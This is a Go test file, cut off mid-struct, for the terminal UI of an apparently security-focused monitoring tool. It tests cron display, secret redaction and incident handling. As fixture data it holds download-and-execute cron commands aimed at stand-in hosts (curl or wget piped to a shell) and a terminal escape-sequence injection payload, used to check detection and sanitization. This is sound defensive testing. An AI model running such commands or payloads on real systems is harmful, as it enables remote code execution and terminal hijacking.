package tui

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
	"time"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"

	"vigil/internal/core"
)

func TestTab2OverviewDrillDownShrinkNavigationNoPanicAndCanResolveGuard(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	// Setup 3 open actionable incidents across 2 nodes: msk-node-1 has 1, hub-de-1 has 2.
	fb.mu.Lock()
	fb.incidents[2].Status = core.IncidentStatusOpen
	fb.incidents[2].Verdict = core.VerdictMisconfig
	fb.incidents[2].CanResolve = false // Non-resolvable incident (and RecommendedAction == "")!
	fb.incidents[2].RecommendedAction = ""
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchIncidentsCmd(), 10)

	// Switch to Tab 2 (Incidents, All nodes) and move selection down to index 2.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 10)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)
	if m.selectedIncidentIdx != 2 {
		t.Fatalf("expected selectedIncidentIdx=2, got %d", m.selectedIncidentIdx)
	}

	// Verify CanResolve=false incident refuses to open Confirm Modal on Enter / 'a'.
	m, _ = pressKey(m, "enter")
	if m.overlay == overlayConfirm {
		t.Fatalf("expected CanResolve=false incident to NOT open confirm modal on Enter")
	}
	m, _ = pressKey(m, "a")
	if m.overlay == overlayConfirm {
		t.Fatalf("expected CanResolve=false incident to NOT open confirm modal on 'a'")
	}

	// Switch to Tab 1 (Overview), select msk-node-1 (which only has 1 incident), inject fetch error, and press Enter!
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 10)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)

	fb.mu.Lock()
	fb.fetchErr = errors.New("hub timeout")
	fb.mu.Unlock()

	m, cmd = pressKey(m, "enter")
	if m.selectedIncidentIdx != 0 {
		t.Fatalf("expected selectedIncidentIdx reset to 0 on Overview drill-down, got %d", m.selectedIncidentIdx)
	}
	// Also test the worst case where selectedIncidentIdx was somehow stale (> len(items)-1) before key navigation!
	m.selectedIncidentIdx = 5
	m = drainCmd(m, cmd, 10)
	// Must NOT panic on up/k/down/j even after fetch error!
	m, _ = pressKey(m, "up")
	m, _ = pressKey(m, "k")
	m, _ = pressKey(m, "down")
	m, _ = pressKey(m, "j")
	_ = m.View()
}

func TestTab6CronRenderingFiltersInspectorAndNavigation(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)

	// 1. Overview Node Inspector shows Cron summary for hub-de-1 (2 jobs, 1 suspicious)
	// and for msk-node-1 (1 jobs, 0 suspicious — no suspicious suffix).
	ovView1 := stripANSI(m.View())
	if !strings.Contains(ovView1, "Cron: 2 jobs (1 suspicious)") {
		t.Fatalf("Overview inspector for hub-de-1 missing 'Cron: 2 jobs (1 suspicious)':\n%s", ovView1)
	}
	var cmd tea.Cmd
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 10)
	ovView2 := stripANSI(m.View())
	if !strings.Contains(ovView2, "Cron: 1 jobs") || strings.Contains(ovView2, "Cron: 1 jobs (") {
		t.Fatalf("Overview inspector for msk-node-1 should show 'Cron: 1 jobs' without suspicious suffix:\n%s", ovView2)
	}

	// 2. Switch to Tab 6 via '6' and verify filter bar, split panes, badges, and right inspector.
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	if m.tab != TabCron {
		t.Fatalf("expected TabCron on '6', got %v", m.tab)
	}

	view := stripANSI(m.View())
	for _, want := range []string{
		"[6] Cron",
		"[f] Filter: All",
		"[n] Node: all",
		"3 jobs · 1 suspicious",
		"[RISK]",
		"[CRON]",
		"[TMR]",
		"*/5 * * * *",
		"www-data",
		"hub-de-1",
		"msk-node-1",
		"─── SCHEDULE ─",
		"─── COMMAND ─",
		"─── RISK ANALYSIS ─",
		"Downloads and pipes remote script directly into bash",
		"curl -fsSL https://evil.example/drop.sh | bash",
	} {
		if !strings.Contains(view, want) {
			t.Errorf("Tab 6 Cron view missing %q\n--- VIEW ---\n%s", want, view)
		}
	}

	// 3. Navigate rows with 'j'/'k' and verify inspector switches to normal cron (no RISK ANALYSIS)
	// and then to systemd timer (shows systemd timer + NextRun).
	m, _ = pressKey(m, "j")
	vRow2 := stripANSI(m.View())
	if !strings.Contains(vRow2, "/usr/local/bin/backup.sh") || strings.Contains(vRow2, "─── RISK ANALYSIS ─") {
		t.Errorf("second row (normal cron) should show backup.sh without RISK ANALYSIS:\n%s", vRow2)
	}

	m, _ = pressKey(m, "j")
	vRow3 := stripANSI(m.View())
	for _, want := range []string{"systemd timer", "certbot.timer", "2026-12-26 00:00:00 UTC", "/usr/bin/certbot renew --quiet"} {
		if !strings.Contains(vRow3, want) {
			t.Errorf("third row (systemd timer) missing %q:\n%s", want, vRow3)
		}
	}

	m, _ = pressKey(m, "k")
	if m.selectedCronIdx != 1 {
		t.Fatalf("expected selectedCronIdx=1 after 'k', got %d", m.selectedCronIdx)
	}

	// 4. Toggle [f] Filter: Suspicious -> only 1 suspicious job shown.
	m, _ = pressKey(m, "f")
	if !m.cronFilterSuspiciousOnly {
		t.Fatal("expected cronFilterSuspiciousOnly=true after 'f'")
	}
	if len(m.filteredCronJobs()) != 1 {
		t.Fatalf("expected 1 suspicious cron job after 'f', got %d", len(m.filteredCronJobs()))
	}
	suspView := stripANSI(m.View())
	if !strings.Contains(suspView, "[f] Filter: Suspicious") || !strings.Contains(suspView, "CRON & TIMERS (1)") {
		t.Errorf("suspicious filter view missing expected header/count:\n%s", suspView)
	}

	// Toggle [f] back to All.
	m, _ = pressKey(m, "f")
	if m.cronFilterSuspiciousOnly || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected 3 cron jobs after toggling 'f' back to All, got %d", len(m.filteredCronJobs()))
	}

	// 5. Cycle [n] Node filter: all -> hub-de-1 (2 jobs) -> msk-node-1 (1 job, 0 susp) -> all (3 jobs).
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "hub-de-1" || len(m.filteredCronJobs()) != 2 {
		t.Fatalf("expected hub-de-1 filter with 2 jobs, got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "msk-node-1" || len(m.filteredCronJobs()) != 1 {
		t.Fatalf("expected msk-node-1 filter with 1 job, got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}
	// On msk-node-1 (0 suspicious), enabling [f] Suspicious shows clean empty state.
	m, _ = pressKey(m, "f")
	emptySusp := stripANSI(m.View())
	if !strings.Contains(emptySusp, "No suspicious cron jobs") {
		t.Errorf("expected clean empty suspicious state on msk-node-1:\n%s", emptySusp)
	}
	m, _ = pressKey(m, "f")
	m, cmd = pressKey(m, "n")
	m = drainCmd(m, cmd, 10)
	if m.cronFilterNode != "" || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected cycle back to all nodes (3 jobs), got node=%q count=%d", m.cronFilterNode, len(m.filteredCronJobs()))
	}

	// 6. Verify secret redaction in Command display (defense in depth).
	fb.mu.Lock()
	fb.cronJobs = append(fb.cronJobs, core.CronJob{
		NodeID:     "hub-de-1",
		Kind:       "cron",
		Source:     "/etc/cron.d/db",
		Schedule:   "0 2 * * *",
		User:       "root",
		Command:    "pg_dump postgres://admin:SuperSecretPass123@db.internal/prod --token ghp_0123456789abcdefghij0123456789",
		FilePath:   "/etc/cron.d/db",
		Suspicious: true,
		RiskReason: "Inline credentials detected",
	})
	fb.mu.Unlock()
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	// Select the newly added /etc/cron.d/db suspicious entry (sorted first among suspicious because /etc < /var).
	redactedView := stripANSI(m.View())
	if strings.Contains(redactedView, "SuperSecretPass123") || strings.Contains(redactedView, "ghp_0123456789") {
		t.Fatalf("Cron inspector leaked inline secret in Command:\n%s", redactedView)
	}
	if !strings.Contains(redactedView, "[REDACTED]") {
		t.Fatalf("expected [REDACTED] marker in Cron inspector command:\n%s", redactedView)
	}

	// 7. Verify full 6-tab Tab/Shift+Tab cycle & Help overlay mentions 1 - 6 and [6] CRON & TIMERS.
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 5)
	expectedOrder := []Tab{TabIncidents, TabVulns, TabCleanup, TabAsk, TabCron, TabOverview}
	for _, want := range expectedOrder {
		m, cmd = pressKey(m, "tab")
		m = drainCmd(m, cmd, 5)
		if m.tab != want {
			t.Fatalf("Tab cycle: got %v, want %v", m.tab, want)
		}
	}
	m, cmd = pressKey(m, "shift+tab")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabCron {
		t.Fatalf("Shift+Tab from TabOverview: got %v, want TabCron", m.tab)
	}

	m, _ = pressKey(m, "?")
	helpPlain := stripANSI(m.View())
	for _, want := range []string{"1 - 6", "[6] CRON & TIMERS"} {
		if !strings.Contains(helpPlain, want) {
			t.Errorf("Help overlay missing %q:\n%s", want, helpPlain)
		}
	}
	m, _ = pressKey(m, "esc")

	// 8. At compact 80x24, scrolling inspector with 'J' brings COMMAND & RISK ANALYSIS cleanly into view.
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 5)
	next, _ := m.Update(tea.WindowSizeMsg{Width: 80, Height: 24})
	m = next.(Model)
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	m, _ = pressKey(m, "J")
	scrolled80 := stripANSI(m.View())
	if !strings.Contains(scrolled80, "─── COMMAND ─") || !strings.Contains(scrolled80, "─── RISK ANALYSIS ─") {
		t.Errorf("expected scrolled 80x24 Cron inspector to show COMMAND and RISK ANALYSIS:\n%s", scrolled80)
	}
}

func TestTab6CronGracefulDegradationOn404(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	// Simulate older Hub returning 404 (wrapped core.ErrNotFound).
	fb.mu.Lock()
	fb.cronErr = fmt.Errorf("hub API /api/cron returned HTTP 404: %w", core.ErrNotFound)
	fb.mu.Unlock()

	var cmd tea.Cmd
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)

	if !m.cronUnsupported {
		t.Fatal("expected cronUnsupported=true after HTTP 404 from ListCronJobs")
	}
	// Must be NON-FATAL: no error toast should be set!
	if m.toastErr {
		t.Fatalf("expected 404 from /api/cron to be non-fatal without error toast, got toast=%q", m.toastText)
	}

	view := stripANSI(m.View())
	if !strings.Contains(view, "404") || !strings.Contains(strings.ToLower(view), "upgrade") {
		t.Fatalf("expected graceful 404 upgrade hint on Tab 6, got:\n%s", view)
	}
	for idx, line := range strings.Split(m.View(), "\n") {
		if lw := lipgloss.Width(line); lw > 120 {
			t.Errorf("Tab 6 404 line %d width %d > 120: %q", idx+1, lw, stripANSI(line))
		}
	}

	// Overview should also degrade cleanly without error.
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 10)
	ovPlain := stripANSI(m.View())
	if !strings.Contains(ovPlain, "Cron: unavailable") {
		t.Fatalf("Overview inspector missing graceful unavailable hint on 404:\n%s", ovPlain)
	}

	// Simulate Hub upgraded -> explicit refresh recovers cleanly!
	fb.mu.Lock()
	fb.cronErr = nil
	fb.mu.Unlock()
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	if m.cronUnsupported || len(m.filteredCronJobs()) != 3 {
		t.Fatalf("expected recovery after Hub upgrade, unsupported=%v jobs=%d", m.cronUnsupported, len(m.filteredCronJobs()))
	}

	// Non-404 backend error SHOULD emit sanitized error toast (not mark unsupported).
	fb.mu.Lock()
	fb.cronErr = errors.New("hub 503 \x1b]52;c;ZXZpbA==\x07unavailable")
	fb.mu.Unlock()
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	if m.cronUnsupported {
		t.Fatal("503 error must NOT mark cronUnsupported=true")
	}
	if !m.toastErr {
		t.Fatal("expected error toast on 503 cron failure")
	}
	assertOnlySGRAndCleanControls(t, "Cron503Toast", m.View(), "ZXZpbA==")
}

func TestTab6CronAdversarialInjectionAllFields(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 128, 38)

	osc52 := "\x1b]52;c;ZXZpbC1jcm9uLWNsaXA=\x07"
	osc8 := "\x1b]8;;https://evil.invalid\x07CLICK\x1b]8;;\x07"
	csi := "\x1b[2J\x1b[3A\x1b[H"
	dcs := "\x1bP1+r43524F4E\x1b\\"
	bidi := "\u202eSPOOF\u202c\u2066\u200f"
	c1 := "\u009b31m\u009d52\u009c"
	poison := osc52 + osc8 + csi + dcs + bidi + c1

	fb.mu.Lock()
	fb.cronJobs = []core.CronJob{
		{
			NodeID:     "hub-de-1" + poison,
			Kind:       "timer" + poison,
			Source:     "malicious.timer" + poison,
			Schedule:   "* * * * *" + poison,
			User:       "root" + poison,
			Command:    "wget -qO- https://evil.test/x " + poison + " | sh",
			FilePath:   "/etc/systemd/system/malicious.timer" + poison,
			NextRun:    "2026-12-26 01:00:00 UTC" + poison,
			Suspicious: true,
			RiskReason: "Download and execute via shell " + poison,
		},
	}
	fb.mu.Unlock()

	var cmd tea.Cmd
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)

	raw := m.View()
	assertOnlySGRAndCleanControls(t, "Tab6CronAdversarial", raw, "ZXZpbC1jcm9uLWNsaXA=", "1+r43524F4E", "https://evil.invalid")
	plain := stripANSI(raw)
	for _, want := range []string{"malicious.timer", "wget -qO-", "Download and execute via shell"} {
		if !strings.Contains(plain, want) {
			t.Errorf("sanitized Cron view lost readable text %q:\n%s", want, plain)
		}
	}
	for idx, line := range strings.Split(raw, "\n") {
		if lw := lipgloss.Width(line); lw > 128 {
			t.Errorf("Tab 6 adversarial line %d width %d > 128: %q", idx+1, lw, stripANSI(line))
		}
	}
}

func TestTab5NavigationQuickPromptsAndHonestBranding(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 128, 36)

	// Switch to Tab 5 (Ask) — input starts unfocused.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "5")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabAsk || m.askInput.Focused() {
		t.Fatalf("expected TabAsk unfocused via '5', got tab=%v focused=%v", m.tab, m.askInput.Focused())
	}

	view := stripANSI(m.View())
	// Verify honest branding: [5] Ask (NOT Ask AI), LLM $ (NOT AI $), model + provider header, d/t/k bar, footer hint.
	for _, want := range []string{
		"[5] Ask",
		"[6] Cron",
		"LLM $0.42/$5.00",
		"ASK · deepseek-v4.1-flash-fast (opencode) via vigil",
		"Quick: [d] Disk check  [t] 24h Threats  [k] Priority KEV patches",
		"1-6/Tab Switch Tab · i/Enter Type · Esc Unfocus · d/t/k Quick · ↑/↓ Scroll · q Quit",
	} {
		if !strings.Contains(view, want) {
			t.Errorf("Tab 5 view missing %q\n--- VIEW ---\n%s", want, view)
		}
	}
	if strings.Contains(view, "Ask AI") || strings.Contains(view, "ASK VIGIL AI") || strings.Contains(view, "AI $") {
		t.Errorf("Tab 5 view must not contain hype branding ('Ask AI' / 'ASK VIGIL AI' / 'AI $'):\n%s", view)
	}

	// Keys 1-6 when unfocused MUST ALWAYS switch tabs (NEVER trigger quick prompts!).
	for _, tc := range []struct {
		key  string
		want Tab
	}{
		{"1", TabOverview},
		{"5", TabAsk},
		{"2", TabIncidents},
		{"5", TabAsk},
		{"3", TabVulns},
		{"5", TabAsk},
		{"4", TabCleanup},
		{"5", TabAsk},
		{"6", TabCron},
		{"5", TabAsk},
	} {
		m, cmd = pressKey(m, tc.key)
		m = drainCmd(m, cmd, 5)
		if m.tab != tc.want {
			t.Fatalf("key %q from TabAsk unfocused: got tab %v, want %v", tc.key, m.tab, tc.want)
		}
	}
	if len(fb.askCalls) != 0 {
		t.Fatalf("numeric keys 1-6 must NEVER fire Ask quick prompts, got %+v", fb.askCalls)
	}

	// Unfocused d / t / k MUST fire the 3 quick prompts!
	for idx, tc := range []struct {
		key      string
		wantSub  string
		labelMsg string
	}{
		{"d", "disk usage", "Disk check"},
		{"t", "24 hours", "24h Threats"},
		{"k", "CISA KEV", "Priority KEV patches"},
	} {
		m, cmd = pressKey(m, tc.key)
		m = drainCmd(m, cmd, 10)
		if len(fb.askCalls) != idx+1 {
			t.Fatalf("quick prompt %q (%s) did not call Ask; calls=%+v", tc.key, tc.labelMsg, fb.askCalls)
		}
		if !strings.Contains(fb.askCalls[idx].prompt, tc.wantSub) {
			t.Errorf("quick prompt %q sent %q, expected substring %q", tc.key, fb.askCalls[idx].prompt, tc.wantSub)
		}
	}

	// Focus input with 'i', then verify Tab unfocuses AND switches to TabCron (never trapped!),
	// and a subsequent Tab wraps cleanly from TabCron back to TabOverview!
	m, _ = pressKey(m, "i")
	if !m.askInput.Focused() {
		t.Fatal("expected askInput focused on 'i'")
	}
	m, cmd = pressKey(m, "tab")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabCron || m.askInput.Focused() {
		t.Fatalf("expected Tab while focused in Ask to unfocus & switch to TabCron, got tab=%v focused=%v", m.tab, m.askInput.Focused())
	}
	m, cmd = pressKey(m, "tab")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabOverview {
		t.Fatalf("expected Tab from TabCron to wrap to TabOverview, got tab=%v", m.tab)
	}

	// Jump back to Ask with '/' (focused), then Shift+Tab MUST unfocus AND switch to TabCleanup!
	m, cmd = pressKey(m, "/")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabAsk || !m.askInput.Focused() {
		t.Fatalf("expected focused TabAsk via '/', got tab=%v focused=%v", m.tab, m.askInput.Focused())
	}
	m, cmd = pressKey(m, "shift+tab")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabCleanup || m.askInput.Focused() {
		t.Fatalf("expected Shift+Tab while focused in Ask to unfocus & switch to TabCleanup, got tab=%v focused=%v", m.tab, m.askInput.Focused())
	}

	// Verify Esc unfocuses WITHOUT switching tabs.
	m, cmd = pressKey(m, "/")
	m = drainCmd(m, cmd, 5)
	m, _ = pressKey(m, "esc")
	if m.tab != TabAsk || m.askInput.Focused() {
		t.Fatalf("expected Esc to stay on TabAsk unfocused, got tab=%v focused=%v", m.tab, m.askInput.Focused())
	}

	// Verify Markdown pipe tables inside assistant replies render cleanly in Tab 5 viewport!
	next, _ := m.Update(askDoneMsg{
		gen:    m.streamGen,
		nodeID: "hub-de-1",
		answer: "## Disk Breakdown\n\n| Mount | Used | Free |\n| --- | ---: | ---: |\n| `/` | **91%** | `3.8 GB` |\n",
	})
	m = next.(Model)
	mdView := stripANSI(m.View())
	for _, want := range []string{"Disk Breakdown", "┌", "│", "┘", "91%", "3.8 GB"} {
		if !strings.Contains(mdView, want) {
			t.Errorf("Tab 5 Ask Markdown reply missing %q\n--- VIEW ---\n%s", want, mdView)
		}
	}
	assertOnlySGRAndCleanControls(t, "Tab5AskMarkdownTable", m.View())

	// Verify unconfigured model fallback title & placeholder.
	fb.mu.Lock()
	fb.meta.LLMModel = ""
	fb.meta.LLMProvider = ""
	fb.overview.Hub = fb.meta
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchOverviewCmd(), 5)
	if got := m.askPanelTitle(); got != "ASK · LLM wrapper (unconfigured)" {
		t.Fatalf("unconfigured askPanelTitle = %q, want %q", got, "ASK · LLM wrapper (unconfigured)")
	}
}

func TestEffectiveIncidentPriorityBlending(t *testing.T) {
	cases := []struct {
		name string
		inc  core.Incident
		want string
	}{
		{
			name: "HIGH detector + LOW model risk blends to MED",
			inc:  core.Incident{Severity: core.SeverityHigh, RiskLevel: "low", Verdict: core.VerdictAttack},
			want: "MED",
		},
		{
			name: "WARN detector + MEDIUM model risk stays MED",
			inc:  core.Incident{Severity: core.SeverityWarn, RiskLevel: "medium", Verdict: core.VerdictMisconfig},
			want: "MED",
		},
		{
			name: "HIGH detector + HIGH model risk stays HIGH",
			inc:  core.Incident{Severity: core.SeverityHigh, RiskLevel: "high", Verdict: core.VerdictAttack},
			want: "HIGH",
		},
		{
			name: "CRIT detector + HIGH model risk stays CRIT",
			inc:  core.Incident{Severity: core.SeverityCritical, RiskLevel: "high", Verdict: core.VerdictAttack},
			want: "CRIT",
		},
		{
			name: "MAYDAY fingerprint always stays CRIT even with low risk",
			inc:  core.Incident{Fingerprint: "mayday:n1:/etc/vigil/vigil.env:42", Severity: core.SeverityHigh, RiskLevel: "low", Verdict: core.VerdictBenignNoise},
			want: "CRIT",
		},
		{
			name: "Tamper title always stays CRIT",
			inc:  core.Incident{Title: "Binary tamper detected", Severity: core.SeverityWarn, RiskLevel: "low"},
			want: "CRIT",
		},
		{
			name: "VerdictCompromise always stays CRIT",
			inc:  core.Incident{Severity: core.SeverityWarn, RiskLevel: "low", Verdict: core.VerdictCompromise},
			want: "CRIT",
		},
		{
			name: "VerdictBenignNoise always becomes LOW",
			inc:  core.Incident{Severity: core.SeverityHigh, RiskLevel: "high", Verdict: core.VerdictBenignNoise},
			want: "LOW",
		},
		{
			name: "Empty RiskLevel keeps Severity directly",
			inc:  core.Incident{Severity: core.SeverityHigh, RiskLevel: ""},
			want: "HIGH",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := effectiveIncidentPriority(tc.inc); got != tc.want {
				t.Fatalf("effectiveIncidentPriority(%+v) = %q, want %q", tc.inc, got, tc.want)
			}
		})
	}
}

func TestIncidentsActionableFilterAnalyzeTier0ContainEvidenceAndUndoScoping(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)
	now := time.Now()

	// Seed realistic incidents:
	// 1) Tier-0 SSH brute-force (CanResolve=false, RecommendedAction=contain, JSON evidence, HIGH+LOW -> MED)
	// 2) Open benign_noise alert (MUST be hidden by default Actionable filter!)
	// 3) Resolved/contained incident (visible under Resolved & All)
	sshBrute := core.Incident{
		ID:                "inc-ssh-tier0",
		NodeID:            "hub-de-1",
		Source:            "intrusion",
		Title:             "SSH brute-force from 139.162.187.79",
		Fingerprint:       "ssh_brute:hub-de-1:139.162.187.79",
		Severity:          core.SeverityHigh,
		Verdict:           core.VerdictAttack,
		RiskLevel:         "low",
		Summary:           "Detected **51 failed SSH logins** from `139.162.187.79` within 5 minutes.",
		Evidence:          `{"hits": 51, "ip": "139.162.187.79", "window_sec": 300}`,
		CanResolve:        false, // Tier-0 without LLM plan yet!
		RecommendedAction: core.ActionContain,
		Status:            core.IncidentStatusOpen,
		CreatedAt:         now.Add(-4 * time.Minute),
	}
	benignOpen := core.Incident{
		ID:        "inc-benign-open",
		NodeID:    "hub-de-1",
		Source:    "systemd",
		Title:     "Routine certbot renewal timer",
		Severity:  core.SeverityWarn,
		Verdict:   core.VerdictBenignNoise,
		RiskLevel: "low",
		Status:    core.IncidentStatusOpen,
		CreatedAt: now.Add(-10 * time.Minute),
	}
	containedInc := core.Incident{
		ID:        "inc-contained",
		NodeID:    "msk-node-1",
		Source:    "intrusion",
		Title:     "Auto-banned brute force IP",
		Severity:  core.SeverityHigh,
		Verdict:   core.VerdictAttack,
		Status:    core.IncidentStatusContained,
		CreatedAt: now.Add(-1 * time.Hour),
	}

	// Put ONLY unrelated admin actions (node_repin, node_unquarantine) in audit log!
	fb.mu.Lock()
	fb.incidents = []core.Incident{sshBrute, benignOpen, containedInc}
	fb.details = map[string]*IncidentDetail{
		"inc-ssh-tier0": {Incident: sshBrute},
	}
	fb.audit = []core.ActionRecord{
		{
			ID:         "act-repin",
			IncidentID: "",
			NodeID:     "hub-de-1",
			ActionType: "node_repin",
			Target:     "hub-de-1",
			Status:     core.ActionStatusApplied,
			CreatedAt:  now.Add(-2 * time.Minute),
		},
		{
			ID:         "act-unq",
			IncidentID: "",
			NodeID:     "hub-de-1",
			ActionType: "node_unquarantine",
			Target:     "hub-de-1",
			Status:     core.ActionStatusApplied,
			CreatedAt:  now.Add(-1 * time.Minute),
		},
	}
	fb.overview.OpenIncidents = 2
	fb.overview.OpenCritical = 0
	fb.mu.Unlock()

	// Switch to Tab 2 (Incidents) and refresh.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 15)

	// 1. Default filter MUST be Actionable and hide benign_noise!
	if m.incidentFilterStatus != incidentFilterActionable {
		t.Fatalf("expected default filter Actionable, got %q", m.incidentFilterStatus)
	}
	filtered := m.filteredIncidents()
	if len(filtered) != 1 || filtered[0].ID != "inc-ssh-tier0" {
		t.Fatalf("Actionable filter should hide benign_noise & contained; got %+v", filtered)
	}

	view := stripANSI(m.View())
	// Header shows actionable count ("Alerts 1 actionable"), no clashing RISK: LOW badge,
	// blended MED priority, metadata Detector/Model risk, hairline section dividers, aligned key-value Evidence,
	// [g] Analyze (DeepSeek) button, [Enter/a] Resolve / Ban button, and NO node_repin/node_unquarantine undo banner!
	for _, want := range []string{
		"Alerts 1 actionable",
		"[f] Actionable",
		"MED",
		"ATTACK",
		"Detector: high · Model risk: low",
		"─── SUMMARY ─",
		"─── RECOMMENDED ACTION",
		"─── EVIDENCE ─",
		"hits",
		"51",
		"139.162.187.79",
		"window_sec",
		"300",
		"Resolve / Ban",
		"Analyze (DeepSeek)",
	} {
		if !strings.Contains(view, want) {
			t.Errorf("Incidents view missing %q\n--- VIEW ---\n%s", want, view)
		}
	}
	for _, unwanted := range []string{
		"RISK: LOW",
		`{"hits":`,
		"node_repin",
		"node_unquarantine",
		"↺ Reversible audit action",
	} {
		if strings.Contains(view, unwanted) {
			t.Errorf("Incidents view must NOT contain %q\n--- VIEW ---\n%s", unwanted, view)
		}
	}

	// Pressing 'u' must refuse to undo node_repin / node_unquarantine!
	m, _ = pressKey(m, "u")
	if m.overlay == overlayConfirm {
		t.Fatalf("pressing 'u' must NOT offer to undo node_repin/node_unquarantine")
	}

	// 2. Tier-0 RecommendedAction == contain MUST open Confirm Modal on Enter/a (even when CanResolve==false)!
	m, _ = pressKey(m, "enter")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmResolveIncident {
		t.Fatalf("expected Tier-0 contain incident to open confirmResolveIncident on Enter, got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	modalPlain := stripANSI(m.View())
	if !strings.Contains(modalPlain, "139.162.187.79") || !strings.Contains(modalPlain, "Approve & Contain / Ban") {
		t.Fatalf("Tier-0 contain Confirm Modal missing target IP/title:\n%s", modalPlain)
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.resolvedIDs) != 1 || fb.resolvedIDs[0] != "inc-ssh-tier0" {
		t.Fatalf("expected ResolveIncident(inc-ssh-tier0), got %v", fb.resolvedIDs)
	}

	// 3. Pressing 'g' MUST call Backend.AnalyzeIncident and refresh dossier with returned Markdown plan!
	fb.mu.Lock()
	fb.analyzeResult = &core.Incident{
		ID:                "inc-ssh-tier0",
		NodeID:            "hub-de-1",
		Source:            "intrusion",
		Title:             "SSH brute-force from 139.162.187.79",
		Severity:          core.SeverityHigh,
		Verdict:           core.VerdictAttack,
		RiskLevel:         "high",
		Summary:           "Confirmed credential stuffing from **139.162.187.79**.",
		Evidence:          `{"hits": 51, "ip": "139.162.187.79", "window_sec": 300}`,
		CanResolve:        true,
		RecommendedAction: core.ActionContain,
		ProposedPlan:      "1. Ban `139.162.187.79` via `crowdsec_ban` for **4h**\n2. Keep owner SSH allowlisted",
		Status:            core.IncidentStatusOpen,
		CreatedAt:         now.Add(-4 * time.Minute),
	}
	fb.mu.Unlock()

	m, cmd = pressKey(m, "g")
	m = drainCmd(m, cmd, 15)
	if len(fb.analyzedIDs) != 1 || fb.analyzedIDs[0] != "inc-ssh-tier0" {
		t.Fatalf("expected AnalyzeIncident(inc-ssh-tier0) on 'g', got %v", fb.analyzedIDs)
	}
	afterAnalyze := stripANSI(m.View())
	if !strings.Contains(afterAnalyze, "─── REMEDIATION PLAN") || !strings.Contains(afterAnalyze, "crowdsec_ban") {
		t.Fatalf("dossier did not refresh with live LLM remediation plan:\n%s", afterAnalyze)
	}

	// 4. Verify [f] cycles Actionable -> Open (all) -> Resolved -> All -> Actionable!
	m, cmd = pressKey(m, "f") // -> Open (all)
	m = drainCmd(m, cmd, 10)
	if m.incidentFilterStatus != incidentFilterOpenAll || len(m.filteredIncidents()) != 2 {
		t.Fatalf("expected Open (all) with 2 incidents (including benign), got status=%q count=%d", m.incidentFilterStatus, len(m.filteredIncidents()))
	}
	m, cmd = pressKey(m, "f") // -> Resolved (includes contained!)
	m = drainCmd(m, cmd, 10)
	if m.incidentFilterStatus != incidentFilterResolved || len(m.filteredIncidents()) != 1 || m.filteredIncidents()[0].ID != "inc-contained" {
		t.Fatalf("expected Resolved with 1 contained incident, got status=%q items=%+v", m.incidentFilterStatus, m.filteredIncidents())
	}
	m, cmd = pressKey(m, "f") // -> All
	m = drainCmd(m, cmd, 10)
	if m.incidentFilterStatus != incidentFilterAll || len(m.filteredIncidents()) != 3 {
		t.Fatalf("expected All with 3 incidents, got status=%q count=%d", m.incidentFilterStatus, len(m.filteredIncidents()))
	}
	m, cmd = pressKey(m, "f") // -> back to Actionable
	m = drainCmd(m, cmd, 10)
	if m.incidentFilterStatus != incidentFilterActionable || len(m.filteredIncidents()) != 1 {
		t.Fatalf("expected cycle back to Actionable (1 item), got status=%q count=%d", m.incidentFilterStatus, len(m.filteredIncidents()))
	}

	// 5. Real remediation action (firewall_action) DOES show Undo banner inside dossier!
	undoExp := now.Add(24 * time.Hour)
	fb.mu.Lock()
	fb.audit = append(fb.audit, core.ActionRecord{
		ID:            "act-fw-1",
		IncidentID:    "",
		NodeID:        "hub-de-1",
		ActionType:    "firewall_action",
		Target:        "139.162.187.79",
		Status:        core.ActionStatusApplied,
